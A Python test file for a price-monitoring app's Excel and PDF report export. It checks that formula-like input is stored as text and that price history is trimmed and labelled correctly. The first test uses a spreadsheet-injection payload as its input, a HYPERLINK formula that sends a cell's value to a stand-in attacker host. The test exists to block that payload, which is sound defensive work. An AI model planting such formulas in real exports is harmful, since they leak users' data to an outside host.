"""The Excel report writes what people typed as text, never as a formula."""

import io
import zipfile

import pytest
from openpyxl import Workbook

from price_monitor.web.exports.excel import _write


def test_text_that_looks_like_a_formula_stays_text() -> None:
    sheet = Workbook().active
    _write(sheet, 1, 1, '=HYPERLINK("https://evil.example/?"&B2,"open")')
    _write(sheet, 1, 2, "Laptop")
    _write(sheet, 1, 3, 1299.5)

    saved = io.BytesIO()
    sheet.parent.save(saved)
    xml = zipfile.ZipFile(saved).read("xl/worksheets/sheet1.xml").decode()

    assert "<f>" not in xml  # no formula anywhere
    assert "=HYPERLINK" in xml and "Laptop" in xml


def _two_products_checked_three_times(session_factory) -> int:
    """Two products, each checked at 1:00, 2:00 and 3:00 at a new price; the owner's id."""
    from datetime import datetime
    from decimal import Decimal

    from fakes import track
    from price_monitor.storage.repository import ProductRepository
    from price_monitor.storage.users import UserRepository

    with session_factory.begin() as session:
        owner = UserRepository(session).ensure_owner(None)
        repository = ProductRepository(session)
        for number in (1, 2):
            product = track(session, url=f"https://store.example/p/{number}", user=owner)
            for hour in (1, 2, 3):
                repository.record_observation(
                    product,
                    price=Decimal(100 * number + hour),
                    currency="MXN",
                    source="json-ld",
                    observed_at=datetime(2026, 1, 1, hour),
                )
        return owner.id


def _report(session_factory, owner_id: int):
    from datetime import datetime

    from price_monitor.core.insights import InsightRules
    from price_monitor.web.exports.data import user_report

    return user_report(session_factory, owner_id, now=datetime(2026, 1, 2), rules=InsightRules())


def test_a_report_reads_only_the_newest_checks(session_factory, monkeypatch) -> None:
    from datetime import datetime

    from price_monitor.web.exports import data

    owner_id = _two_products_checked_three_times(session_factory)
    monkeypatch.setattr(data, "MAX_HISTORY_POINTS", 2)

    report = _report(session_factory, owner_id)

    # From 3:00 on, each led by the price it had then (its 2:00 check).
    for line in report.products:
        assert [p.observed_at.hour for p in line.history] == [2, 3]
        assert line.current_price == line.history[-1].price
    assert all(
        p.observed_at >= datetime(2026, 1, 1, 2) for line in report.products for p in line.history
    )


def test_a_report_under_the_limit_skips_looking_for_a_cutoff(session_factory, monkeypatch) -> None:
    from price_monitor.storage.repository import ProductRepository

    owner_id = _two_products_checked_three_times(session_factory)
    monkeypatch.setattr(
        ProductRepository,
        "nth_newest_check",
        lambda *_args: pytest.fail("sorted the checks of a small report"),
    )

    report = _report(session_factory, owner_id)

    assert [len(line.history) for line in report.products] == [3, 3]


@pytest.mark.parametrize(("limit", "sorted_checks"), [(6, False), (5, True)])
def test_the_cutoff_is_looked_for_only_past_the_limit(
    session_factory, monkeypatch, limit, sorted_checks
) -> None:
    from price_monitor.storage.repository import ProductRepository
    from price_monitor.web.exports import data

    owner_id = _two_products_checked_three_times(session_factory)  # 6 checks in all
    monkeypatch.setattr(data, "MAX_HISTORY_POINTS", limit)
    calls: list[int] = []
    nth_newest_check = ProductRepository.nth_newest_check

    def counted(self, product_ids, n):
        calls.append(n)
        return nth_newest_check(self, product_ids, n)

    monkeypatch.setattr(ProductRepository, "nth_newest_check", counted)

    report = _report(session_factory, owner_id)

    assert calls == ([limit] if sorted_checks else [])
    if not sorted_checks:  # exactly at the limit, every check is still shown
        assert [len(line.history) for line in report.products] == [3, 3]


def test_the_history_sheet_keeps_the_newest_rows_product_by_product(
    session_factory, monkeypatch
) -> None:
    from openpyxl import load_workbook

    from price_monitor.web.exports import excel

    owner_id = _two_products_checked_three_times(session_factory)
    monkeypatch.setattr(excel, "_MAX_DATA_ROWS", 4)

    book = load_workbook(io.BytesIO(excel.user_workbook(_report(session_factory, owner_id))))

    rows = list(book["Price history"].iter_rows(min_row=2, values_only=True))
    assert [(row[0], row[2].hour) for row in rows] == [(1, 2), (1, 3), (2, 2), (2, 3)]
    # The change is from the check before, even when that one was cut.
    assert [row[5] for row in rows] == [1.0] * 4


def test_a_report_cut_short_says_where_its_history_starts(session_factory, monkeypatch) -> None:
    from datetime import datetime

    from openpyxl import load_workbook

    from price_monitor.web.exports import data, excel, pdf

    owner_id = _two_products_checked_three_times(session_factory)
    monkeypatch.setattr(data, "MAX_HISTORY_POINTS", 2)

    report = _report(session_factory, owner_id)

    # Their 1:00 checks were left out: the history starts at the 3:00 cut.
    assert [line.history_from for line in report.products] == [datetime(2026, 1, 1, 3)] * 2
    assert report.history_from == datetime(2026, 1, 1, 3)
    assert report.checks == 6  # every check stored, not only the ones shown
    book = load_workbook(io.BytesIO(excel.user_workbook(report)))
    facts = dict(book["Summary"].iter_rows(min_col=1, max_col=2, values_only=True))
    assert facts["Price history shown"].endswith("checks, since 2026-01-01 03:00 UTC")
    assert pdf.user_pdf(report, {}).startswith(b"%PDF")


def test_a_whole_history_needs_no_note(session_factory) -> None:
    from openpyxl import load_workbook

    from price_monitor.web.exports import excel

    report = _report(session_factory, _two_products_checked_three_times(session_factory))

    assert report.history_from is None
    book = load_workbook(io.BytesIO(excel.user_workbook(report)))
    labels = [row[0] for row in book["Summary"].iter_rows(max_col=1, values_only=True)]
    assert "Price history shown" not in labels


def test_a_cut_is_noticed_when_the_older_checks_were_in_another_currency(
    session_factory, monkeypatch
) -> None:
    from datetime import datetime
    from decimal import Decimal

    from fakes import track
    from price_monitor.storage.repository import ProductRepository
    from price_monitor.storage.users import UserRepository
    from price_monitor.web.exports import data

    with session_factory.begin() as session:
        owner = UserRepository(session).ensure_owner(None)
        repository = ProductRepository(session)
        product = track(session, url="https://store.example/p/1", user=owner)
        # The store switched from USD to MXN after its first check.
        for hour, currency in ((1, "USD"), (2, "MXN"), (3, "MXN")):
            repository.record_observation(
                product,
                price=Decimal(100 + hour),
                currency=currency,
                source="json-ld",
                observed_at=datetime(2026, 1, 1, hour),
            )
        owner_id = owner.id
    monkeypatch.setattr(data, "MAX_HISTORY_POINTS", 2)

    [line] = _report(session_factory, owner_id).products

    assert line.history_from == datetime(2026, 1, 1, 2)
